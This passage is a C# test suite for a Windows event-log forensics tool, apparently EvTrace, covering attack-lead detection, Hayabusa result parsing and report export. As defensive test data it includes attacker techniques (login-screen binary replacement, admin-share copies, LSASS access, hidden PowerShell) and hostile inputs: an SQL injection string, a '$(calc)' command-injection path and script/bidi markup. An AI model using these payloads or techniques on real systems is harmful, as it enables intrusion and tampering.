        Check.Equal(0, Run(As(@"C:\Windows\System32\cmd.exe", "Cmd.Exe", "Windows Command Processor"), As(@"C:\Tools\PsExec64.exe", "psexec.c", "Execute processes remotely"), As(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe", "powershell_ise.EXE", "Windows PowerShell ISE"), As(@"C:\Tools\notes.exe", "-", "-"), As(@"C:\Tools\n2.exe", "?", "")).Leads.Count(x => x.Title.Contains("another name")), "own names");
    }
    [Test("Leads: a replaced login screen program, but not the real one")]
    public static void Login()
    {
        var l = Run(Start(0, @"C:\osk.exe", @"C:\osk.exe", @"C:\Windows\System32\Utilman.exe"), Start(5, @"C:\Windows\System32\whoami.exe", "whoami", @"C:\osk.exe")).Leads.Single(x => x.Title.Contains("login screen")); Check.True(!l.Weaker && l.EventCount == 2 && l.Title.StartsWith("osk.exe was replaced"), l.Title);
        Check.True(Run(Start(0, @"C:\Windows\System32\cmd.exe", "cmd", @"C:\Windows\System32\sethc.exe")).Leads.Any(x => x.Title == "The login screen started a command prompt"), "shell"); Check.Equal(0, Run(Start(0, @"C:\Windows\System32\osk.exe", "osk", @"C:\Windows\System32\Utilman.exe")).Leads.Count, "the real one");
    }
    [Test("Leads: programs written to an administrator share, but not reading, documents or ordinary shares")]
    public static void Copied()
    {
        string Share(string share, string file, string access, double s = 0) => Sec(5145, "A", s, ("ShareName", share), ("RelativeTargetName", file), ("AccessMask", access), ("SubjectUserName", "bob"), ("SubjectDomainName", "LAB"), ("IpAddress", "10.0.0.5"));
        var l = Run(Share(@"\\*\C$", @"Users\malwr.exe", "0x2"), Share(@"\\*\C$", "setup.bat", "0x12019f", 1), Share(@"\\*\C$", "setup.bat", "0x2", 2)).Leads.Single(); Check.True(!l.Weaker && l.Title == "2 programs were copied here from 10.0.0.5", l.Title);
        Check.Equal(0, Run(Share(@"\\*\C$", "a.exe", "0x1"), Share(@"\\*\C$", "a.docx", "0x2"), Share(@"\\*\Public", "a.exe", "0x2"), Share(@"\\*\IPC$", "svcctl", "0x3")).Leads.Count, "ordinary");
    }
    [Test("Leads: one account reaching several computers quickly, but not over months")]
    public static void Spread()
    {
        var l = Only(Run(On(0, "bob", "10.0.0.5", "A"), On(500, "bob", "10.0.0.57", "B"), On(960, "bob", "10.0.0.57", "C")), LeadKind.Spreading); Check.Equal("LAB\\bob reached 3 computers in 16 minutes", l.Title, "title");
        Check.Equal(0, Run(On(0, "bob", "10.0.0.5", "A"), On(900_000, "bob", "10.0.0.5", "B"), On(1_900_000, "bob", "10.0.0.5", "C")).Leads.Count, "slow");
    }
    [Test("Leads: rare programs need at least three computers to compare, and say so otherwise")]
    public static void Rare()
    {
        string[] Hosts(int n) => [.. Enumerable.Range(0, n).SelectMany(h => new[] { Start(h, "C:\\Windows\\notepad.exe", "notepad", host: "PC" + h) }), Start(50, "C:\\Tools\\odd.exe", "odd", host: "PC0")];
        var three = Run(Hosts(3)); Check.Equal("odd.exe: a program found only here", three.Leads.Single().Title, "rare"); Check.True(three.Leads[0].Weaker, "weaker");
        var two = Run(Hosts(2)); Check.Equal(0, two.Leads.Count, "too few"); Check.True(two.NotChecked.Any(n => n.StartsWith("What is rare")), "said");
    }
    [Test("Leads: quiet logs give no leads but still say what was not recorded")]
    public static void Quiet()
    {
        var r = Run(On(0, "bob", "10.0.0.5")); Check.Equal(0, r.Leads.Count, "none"); Check.True(r.NotChecked.Any(n => n == "Programs that ran: not recorded on A."), string.Join("|", r.NotChecked)); Check.True(!r.NotChecked.Any(n => n.StartsWith("Logons")), "logons were");
    }
    [Test("Leads: the same log imported in two files counts once")]
    public static void Twice()
    {
        using var t = new TempStore(); string[] xml = [.. Enumerable.Range(0, 9).Select(i => Fail(i, "bob", "10.0.0.5"))]; t.Add(xml); t.Add(xml); Check.Equal(9L, new LeadEngine(t.Store).Run().Leads.Single().EventCount, "events");
    }
    [Test("Leads: a dismissed lead stays dismissed after a restart, and returns when it gains a new sign")]
    public static void Dismiss()
    {
        using var t = new TempStore(); t.Add([.. Enumerable.Range(0, 9).Select(i => Fail(i, "bob", "10.0.0.5"))]); var l = new LeadEngine(t.Store).Run().Leads.Single(); t.Store.DismissLead(l.Id, l.Title); t.Reopen();
        Check.Equal(l.Id, t.Store.DismissedLeads().Single().Id, "kept"); t.Add(Fail(12, "bob", "10.0.0.5")); Check.Equal(l.Id, new LeadEngine(t.Store).Run().Leads.Single().Id, "more of the same"); t.Add(On(20, "bob", "10.0.0.5")); Check.True(new LeadEngine(t.Store).Run().Leads.Single().Id != l.Id, "a success is new"); t.Store.RestoreLead(l.Id); Check.Equal(0, t.Store.DismissedLeads().Count, "restored");
    }
    [Test("Leads: hostile and damaged values do not stop the checks")]
    public static void Hostile()
    {
        var r = Run(Event(Scm, 7045, "A", 0, ("ServiceName", "x'); DROP TABLE events;--"), ("ImagePath", new string('"', 5000))), Sec(4698, "A", 1, ("TaskName", ""), ("TaskContent", "&lt;Command&gt;" + new string('a', 200_000))), Start(2, "\\", ""), Sec(4625, "A", 3, ("TargetUserName", ""), ("IpAddress", "999.1.1.1")), Sec(4732, "A", 4, ("TargetSid", "S-1-5-32-544")), Sec(4624, "", 5), "<Event>broken");
        Check.True(r.NotChecked.Count > 0, "finished");
    }
}

/// <summary>Reading Hayabusa's results and writing its command. EvTrace never runs Hayabusa, so no program is needed here. Real results are tested with "haya".</summary>
public static class HayabusaTests
{
    static string Problem(Action a) { try { a(); } catch (HayabusaException e) { return e.Message; } throw new Exception("no problem was reported"); }
    static string Row(string rec, int id, string time, string title, string level, string file = "a.evtx") => $"{{ \"Timestamp\":\"{time}\",\"RuleTitle\":\"{title}\",\"Level\":\"{level}\",\"EventID\":{id},\"RecordID\":{rec},\"RuleAuthor\":\"Ann, Ben\",\"RuleID\":\"id-{title}\"{(file.Length > 0 ? $",\"EvtxFile\":\"/x/{file}\"" : "")} }}";
    static List<ScanFile> Files(TempStore t) => [.. t.Store.Evidence().Select(e => new ScanFile(e.Id, e.Path, e.Name, e.Sha256, e.Size))];
    static string At(string rec, string time, int id = 7) => EventAt("P", id, "A", time, rec, ("k", "v" + rec));

    [Test("Hayabusa results: matched to events by file, record, event ID and time")]
    public static void Match()
    {
        using var t = new TempStore(); t.Add(At("5", "2026-12-23T10:00:00.1234567Z"), At("5", "2026-12-23T11:00:00Z"), At("6", "2026-12-23T12:00:00Z")); var f = Files(t); f[0] = f[0] with { Name = "a.evtx" };
        string file = t.File(string.Join("\n", Row("5", 7, "2026-12-23T11:00:00Z", "Later", "high"), Row("5", 7, "2026-12-23T10:00:00.123456Z", "Cut time", "crit"), Row("6", 8, "2026-12-23T12:00:00Z", "Other ID", "high"), Row("99", 7, "2026-12-23T12:00:00Z", "No such record", "med"), "not json", "{}", Row("6", 7, "2026-12-23T12:00:00Z", "Other file", "high", "77.evtx")), "r.jsonl");
        var r = Hayabusa.ReadResults(file, f); Check.Equal(4, r.ByFile[1].Count, "results for this log"); Check.Equal("77.evtx", r.Missing.Single(), "a log that is not in the case"); Check.Equal(2L, t.Store.SaveScan(1, "x", "", r.ByFile[1]), "unmatched");
        var hits = t.Store.Alerts(); Check.Equal("Cut time,Later", string.Join(",", hits.Select(h => h.Title)), "matched"); Check.Equal("2026-12-23 11:00:00.0000000", t.Store.Rows([hits[1].Key])[0].Utc, "the right one of two equal record numbers"); Check.Equal(AlertLevel.Critical, hits[0].Level, "short level name"); Check.True(new LeadEngine(t.Store).Run().Leads.All(l => l.Rules.All(x => x.Text.Contains("Rule by Ann, Ben")) && l.RulesNote.Contains("Ann, Ben")), "authors are named");
        t.Store.SaveScan(1, "x", "", [new Alert("99", 7, null, "r", "No match", AlertLevel.High)], default, true); Check.Equal(2, t.Store.Alerts().Count, "results for another log change nothing here"); t.Store.SaveScan(1, "x", "", []); Check.Equal(0, t.Store.Alerts().Count, "a new scan replaces the old one");
    }
    [Test("Hayabusa results: same name on two computers, other time zones, and logs that are not in the case")]
    public static void Elsewhere()
    {
        using var t = new TempStore(); t.Add(At("5", "2026-12-23T10:00:00Z")); t.Add(At("6", "2026-12-23T11:00:00Z")); var f = Files(t); f = [f[0] with { Name = "Security.evtx", Path = @"D:\a\Security.evtx" }, f[1] with { Name = "Security.evtx", Path = @"D:\b\Security.evtx" }];
        string file = t.File(string.Join("\n", Row("5", 7, "2026-12-23T10:00:00Z", "First", "high", "Security.evtx"), Row("6", 7, "2026-12-23 03:00:00.000 -08:00", "Second", "high", "security.EVTX"), Row("6", 7, "2026-12-23T11:00:09Z", "Wrong time", "high", "Security.evtx"), "broken"), "results.jsonl");
        Check.True(Hayabusa.FindResults([Path.GetDirectoryName(file)!]).Contains(file), "found beside the logs"); var r = Hayabusa.ReadResults(file, f); Check.Equal(3L, r.All, "read");
        foreach (var (id, a) in r.ByFile) t.Store.SaveScan(id, "x", "", a, default, true); Check.Equal("First,Second", string.Join(",", t.Store.Alerts().Select(a => a.Title).Order()), "each in its own log"); Check.Equal(0L, t.Store.Scans().Sum(s => s.Unmatched), "no false count");
    }
    [Test("Hayabusa results: plain .json, lists, no log names, and nothing found all work")]
    public static void Formats()
    {
        using var t = new TempStore(); t.Add(At("5", "2026-12-23T10:00:00Z")); var f = Files(t); f[0] = f[0] with { Name = "a.evtx" }; string one = Row("5", 7, "2026-12-23T10:00:00Z", "Braces } { and a \\\" quote", "high").Replace(",\"", ",\r\n    \""), two = Row("5", 7, "2026-12-23T10:00:00Z", "Two", "low");
        foreach (var (text, name) in new[] { (one + "\r\n" + two, "a.json"), ($"[{one},{two}]", "b.json") }) { string p = t.File(text, name); Check.True(Hayabusa.LooksLikeResults(p), name); var r = Hayabusa.ReadResults(p, f); Check.True(r.All == 2 && r.ByFile[1][0].Title == "Braces } { and a \" quote", name + ": " + r.All); }
        var bare = Hayabusa.ReadResults(t.File(Row("5", 7, "2026-12-23T10:00:00Z", "T", "high", ""), "c.jsonl"), f); Check.True(bare.ByFile.Count == 0 && bare.AnyFile.Count == 1, "no log named"); Check.Equal(0L, t.Store.SaveScan(1, "x", "", bare.AnyFile, default, true), "still matched"); Check.Equal(0L, Hayabusa.ReadResults(t.File("\n", "d.jsonl"), f).All, "nothing found");
    }
    [Test("Hayabusa results: other files are refused with a reason")]
    public static void Refused()
    {
        using var t = new TempStore(); t.Add(At("5", "2026-12-23T10:00:00Z")); var f = Files(t); string P(string text, string name) => Problem(() => Hayabusa.ReadResults(t.File(text, name), f));
        Check.True(P("a,b", "r.csv").Contains("-t jsonl"), "CSV"); Check.True(P("x", "r.txt").Contains("not a results file"), "text"); Check.True(P("{\"a\":1}", "r.json").Contains("no Hayabusa results"), "other JSON"); Check.True(P("{" + new string(' ', 9 << 20), "big.json").Contains("not a results file"), "endless object"); Check.True(Problem(() => Hayabusa.ReadResults(Path.Combine(t.Dir, "none.json"), f)).Contains("could not be read"), "missing");
        foreach (var (text, name) in new[] { ("{\"a\":1}", "x.jsonl"), ("[1", "y.json"), ("", "z.jsonl"), (Row("5", 7, "", "T", "low"), "w.txt"), (new string('x', 3 << 20), "long.jsonl") }) Check.True(!Hayabusa.LooksLikeResults(t.File(text, name)), name);
    }
    [Test("Hayabusa command: one line for each folder, safe quoting, and it finds the extracted program")]
    public static void Command()
    {
        var c = Hayabusa.Command([@"C:\Case\PC1\Security.evtx", @"C:\Case\PC1\sub\System.evtx", @"c:\case\pc1\Other.evtx", @"D:\It's $(calc)\a.evtx", @"E:\b.evtx"], @"C:\H\hayabusa-9.1.0-win-x64.exe", @"C:\Down\res"); var lines = c.Text.Split("\r\n");
        Check.Equal(@"cd -LiteralPath 'C:\H'", lines[0], "from its own folder, where the rules are"); lines = lines[1..]; Check.True(lines.Length == 3 && c.Outputs.Count == 3 && c.Outputs[2] == @"C:\Down\res-3.jsonl", c.Text); Check.True(lines[0].StartsWith(@"& '.\hayabusa-9.1.0-win-x64.exe' dfir-timeline -d 'C:\Case\PC1' -o 'C:\Down\res-1.jsonl' -t jsonl -p super-verbose"), lines[0]); Check.True(lines[1].Contains(@"-d 'D:\It''s $(calc)'"), lines[1]); Check.True(lines[2].Contains(@"-d 'E:\'"), lines[2]);
        Check.True(Hayabusa.Command([@"C:\x’; calc\a.evtx"], null, "r").Text is var q && q.StartsWith(@".\hayabusa-") && q.Contains(@"'C:\x’’; calc'"), "curly quotes, and no program");
        using var t = new TempStore(); string dir = Path.Combine(t.Dir, "hayabusa-9.1.0-win-x64"); Directory.CreateDirectory(Path.Combine(dir, "rules")); Check.Equal(null, Hayabusa.FindProgram(t.Dir), "no program"); string exe = Path.Combine(dir, "hayabusa-9.1.0-win-x64.exe"); File.WriteAllText(exe, "x"); Check.Equal(exe, Hayabusa.FindProgram(t.Dir)!, "in Downloads"); Check.Equal(exe, Hayabusa.FindProgram(dir)!, "chosen"); Check.True(Hayabusa.LooksLikeFolder(dir) && !Hayabusa.LooksLikeFolder(t.Dir), "dropped");
        Directory.CreateDirectory(Path.Combine(t.Dir, "hayabusa", "x")); File.WriteAllText(Path.Combine(t.Dir, "hayabusa.json"), "{}"); Hayabusa.CleanUp(t.Dir); Check.True(!Directory.Exists(Path.Combine(t.Dir, "hayabusa")) && !File.Exists(Path.Combine(t.Dir, "hayabusa.json")) && File.Exists(exe), "what older versions left is deleted, and nothing else");
    }
    [Test("Leads with Hayabusa: same event, one lead; the rest one lead per rule; low rules together")]
    public static void Merge()
    {
        using var t = new TempStore(); string Ps(double s) => Sysmon(1, "A", s, ("Image", @"C:\Windows\System32\powershell.exe"), ("CommandLine", "powershell -w hidden -c x"), ("ParentImage", @"C:\Windows\explorer.exe"));
        t.Add([Ps(0), .. Enumerable.Range(0, 6).Select(i => Sysmon(10, "A", 10 + i, ("SourceImage", "a.exe"), ("TargetImage", "lsass.exe")))]); Check.True(new LeadEngine(t.Store).Run().Leads.Single().Weaker, "weaker alone"); var own = new LeadEngine(t.Store).Run().Leads.Single();
        var rows = t.Find(new()).OrderBy(r => r.Key).ToList(); Alert A(int i, string title, AlertLevel l) => new(rows[i].RecordId, rows[i].Id, rows[i].Ticks, title, title, l);
        t.Store.SaveScan(1, "1", "2026-01-01", [A(0, "Info", AlertLevel.Informational), A(0, "Low", AlertLevel.Low)]); var same = new LeadEngine(t.Store).Run().Leads.Single(); Check.True(same.Weaker && same.Id == own.Id && same.Rules.Count == 1, "a low rule changes neither strength nor a dismissal");
        t.Store.SaveScan(1, "1", "2026-01-01", [A(0, "Hidden", AlertLevel.High), A(1, "Dump", AlertLevel.High), A(2, "Dump", AlertLevel.High), A(1, "Access", AlertLevel.Medium), A(3, "Access", AlertLevel.Medium), A(4, "L1", AlertLevel.Low), A(5, "L2", AlertLevel.Low)]); var l = new LeadEngine(t.Store).Run().Leads;
        Check.Equal(4, l.Count, "leads"); var ps = l.Single(x => x.FromEvTrace); Check.True(!ps.Weaker && ps.Rules.Single().Title == "Hidden" && ps.Id != own.Id, "both agree"); var dump = l.Single(x => x.Title == "Dump"); Check.True(!dump.Weaker && dump.EventCount == 2 && dump.Rules.Count == 2, "dump"); Check.True(l.Single(x => x.Title == "Access").Weaker, "medium"); Check.True(l.Single(x => x.Title.StartsWith("Low")) is { Weaker: true, EventCount: 2 }, "low");
        t.Store.RemoveScans(); Check.Equal(own.Id, new LeadEngine(t.Store).Run().Leads.Single().Id, "removed"); t.Store.SaveScan(1, "1", "d", [A(1, "Dump", AlertLevel.High)]); t.Store.RemoveEvidence(1); Check.Equal(0, t.Store.Alerts().Count + t.Store.Scans().Count, "removing evidence removes its alerts");
    }
}

public static class ReportTests
{
    static readonly DateTime Now = new(2026, 12, 23, 18, 0, 0, DateTimeKind.Utc);
    static ReportInput Case(TempStore t)
    {
        t.Add([.. Enumerable.Range(0, 20).Select(i => Sec(4625, "PC-7", i, ("TargetUserName", "bob"), ("IpAddress", "10.0.0.5"))), Sysmon(1, "PC-7", 60, ("Image", @"C:\x\<b>&evil\u202Egnp.exe"))]); var rows = t.Find(new()).OrderBy(r => r.Ticks).ToList();
        long a = t.Store.SaveFinding(0, "Password guessing", FindingStatus.Confirmed, "line one\nline two"); t.Store.AddEvidence(a, [.. rows.Take(20).Select(r => r.Key)]); long b = t.Store.SaveFinding(0, "Odd <script>program</script>", FindingStatus.Suspected, ""); t.Store.AddEvidence(b, [rows[20].Key]); t.Store.SaveFinding(0, "Backup job", FindingStatus.RuledOut, "known");
        return new() { Case = "Case 7", Author = "Ana", Summary = "What I think.", NextSteps = "Call IT\nReset bob", Findings = t.Store.Findings(), Evidence = t.Store.Evidence(), Gaps = [("PC-7", ["No PowerShell."])], Version = "1", NowUtc = Now };
    }
    [Test("Report: conclusions, sources, what is missing, and nothing dropped in silence")]
    public static void Contents()
    {
        using var t = new TempStore(); var r = Case(t); string s = Report.ToText(Report.Full(r));
        foreach (var x in new[] { "Case 7", "Prepared by Ana", "What I think.", "Reset bob", "Password guessing (confirmed)", "(20 times, until 2026-12-23 10:00:19)", "line two", "No PowerShell.", t.Store.Evidence()[0].Sha256, "Backup job", "record " }) Check.True(s.Contains(x), "has " + x);
        var many = new Finding { Title = "Many", Status = FindingStatus.Confirmed, Events = [.. Enumerable.Range(0, 40).Select(i => new FindingEvent(new('a', 64), i, i.ToString(), Now.Ticks + i, 1, "P", "H", "C", "", "step " + i))] }; string m = Report.ToText(Report.Full(r with { Findings = [many] })); Check.True(m.Contains("step 9 |") && !m.Contains("step 10 |") && m.Contains("29 more events") && m.Contains("step 39 |"), "a long finding keeps its first events and the last one: " + m);
        string less = Report.ToText(Report.Full(r with { RuledOut = false, Timeline = false, Details = false })); Check.True(!less.Contains("Backup job") && !less.Contains("TIMELINE") && less.Contains("Based on 20 events"), "options"); Check.True(less.Contains("1 thing ruled out"), "says that something was left out");
        string h = Report.ToText(Report.Handover(r)); Check.True(h.IndexOf("Reset bob") < h.IndexOf("Password guessing") && h.Contains("STILL OPEN") && h.Contains("PC-7"), "handover"); string d = Report.Draft(r); Check.True(d.Contains("confirmed on PC-7") && d.Contains("- Password guessing") && !d.Contains("Backup"), d);
        Check.True(Report.ToText(Report.Full(new() { NowUtc = Now })).Contains("Nothing is confirmed."), "an empty case");
    }
    [Test("Report: a record that is in two files is listed once, and both files are named")]
    public static void Twice()
    {
        FindingEvent E(char file, string record, string what) => new(new(file, 64), 1, record, Now.Ticks, 4698, "P", "H", "Security", "", what); var f = new Finding { Title = "T", Status = FindingStatus.Confirmed, Events = [E('a', "7", "task made"), E('b', "7", "task made"), E('b', "8", "other task")] };
        Check.Equal("2 events", f.Count, "count"); string c = CaseSummary.Build("C", [f], [], [], Now); Check.Equal(2, c.Split("Evidence: event").Length - 1, "summary"); Check.Equal(3, f.Events.Count, "every link is kept"); string s = Report.ToText(Report.Full(new() { NowUtc = Now, Findings = [f] })); Check.Equal(3, s.Split("task made").Length, "once in the timeline and once in the finding"); Check.True(s.Contains("file aaaaaaaa, also in bbbbbbbb") && !s.Contains("times, until"), s);
        Check.Equal(2, new Finding { Events = [E('a', "", "x") with { Ordinal = 1 }, E('a', "", "x") with { Ordinal = 2 }] }.Records.Count, "records without a number stay apart");
    }
    [Test("Report: log text cannot add markup, hide characters or break the Word file")]
    public static void Hostile()
    {
        using var t = new TempStore(); var r = Case(t) with { Summary = "bad \u0001\u202E\uD800 \uD83D\uDE00 ]]> end" }; string html = Report.ToHtml(Report.Full(r));
        Check.True(!html.Contains("<script") && !html.Contains("\u202E") && html.Contains("[U+202E]") && html.Contains("&lt;b&gt;&amp;evil") && !html.Contains("href") && !html.Contains("src="), "web page"); Check.Equal("bad [U+0001][U+202E][U+D800] \uD83D\uDE00 ]]> end", Report.Clean(r.Summary), "clean"); Check.Equal("plain", Report.Clean("plain"), "plain");
        string p = Path.Combine(t.Dir, "a.docx"); Exporter.Word(p, Report.Full(r)); using (var z = System.IO.Compression.ZipFile.OpenRead(p)) foreach (var e in z.Entries) { using var s = e.Open(); var x = new System.Xml.XmlDocument(); x.Load(s); } Check.Throws<IOException>(() => Exporter.Word(p, []), "never replaces a file"); Check.Throws<ArgumentException>(() => Exporter.Word(p + ".exe", []), "name");
    }
    [Test("Case file: the next person gets the findings, and they connect to the same logs")]
    public static void HandOver()
    {
        using var a = new TempStore(); Case(a); a.Store.DismissLead("x", "Dull"); string log = Directory.GetFiles(a.Dir, "*.evtx")[0], p = Path.Combine(a.Dir, "c.evcase"); new CaseFile { Name = "Case 7", Findings = [.. a.Store.Findings()], Dismissed = [.. a.Store.DismissedLeads()], Logs = [.. a.Store.Evidence().Select(e => new CaseLog(e.Name, e.Sha256, e.Size))] }.Save(p);
        using var b = new TempStore(); var c = CaseFile.Load(p); b.Store.AddFindings(c.Findings); var f = b.Store.Findings(); Check.Equal(3, f.Count, "findings"); var g = f.Single(x => x.Title == "Password guessing"); Check.True(g.Events.Count == 20 && g.Status == FindingStatus.Confirmed && g.Affected.Any(x => x.Value == "10.0.0.5") && g.Note == "line one\nline two", "whole"); Check.Equal(null, b.Store.Resolve(g.Events[0]), "no log yet"); Check.Equal("Dull", c.Dismissed.Single().Title, "dismissed");
        var src = new FakeSource([.. a.Find(new()).OrderBy(r => r.Key).Select(r => new RawEvent(a.Store.Load(r.Key).Xml, null))]); b.Store.Import(log, src, null, default); Check.True(b.Store.Resolve(g.Events[0]) is long k && b.Store.Load(k).Row.RecordId == g.Events[0].RecordId, "connected");
        foreach (var bad in new[] { "", "{}", "[]", "not json", "{\"EvTraceCase\":9}", "{\"EvTraceCase\":1,\"Findings\":[null]}", "{\"EvTraceCase\":1,\"Findings\":[{\"Title\":\"x\",\"Status\":7}]}", "{\"EvTraceCase\":1,\"Logs\":[{\"Name\":\"a\",\"Sha256\":\"../../x\",\"Size\":1}]}", "{\"EvTraceCase\":1,\"Findings\":null}" }) { string q = Path.Combine(b.Dir, Guid.NewGuid() + ".evcase"); File.WriteAllText(q, bad); Check.Throws<InvalidDataException>(() => CaseFile.Load(q), bad); }
    }
    [Test("Cases: separate folders, last opened first, and deleting touches only EvTrace's files")]
    public static void Cases()
    {
        using var t = new TempStore(); Check.Equal(t.Dir, CaseList.Last(t.Dir), "an older index is the first case"); CaseList.Note(t.Dir, "One"); string two = CaseList.Create(t.Dir); using (var s = new EvTrace.Data.EventStore(Path.Combine(two, "index.db"))) s.CaseName = "Two"; Thread.Sleep(20); CaseList.Note(two, "Two"); File.WriteAllText(Path.Combine(two, "mine.txt"), "keep");
        Check.Equal(two, CaseList.Last(t.Dir), "last"); var all = CaseList.All(t.Dir, t.Dir); Check.True(all.Count == 2 && all[0] is { IsOpen: true, Name: "One" } && all[1].Name == "Two", "list"); Check.Throws<InvalidOperationException>(() => CaseList.Delete(t.Dir, all[0]), "open"); Check.Throws<InvalidOperationException>(() => CaseList.Delete(t.Dir, new("/tmp", "x", default, false)), "elsewhere");
        CaseList.Delete(t.Dir, all[1]); Check.True(File.Exists(Path.Combine(two, "mine.txt")) && !File.Exists(Path.Combine(two, "index.db")) && CaseList.All(t.Dir, "").Count == 1, "deleted");
    }
}
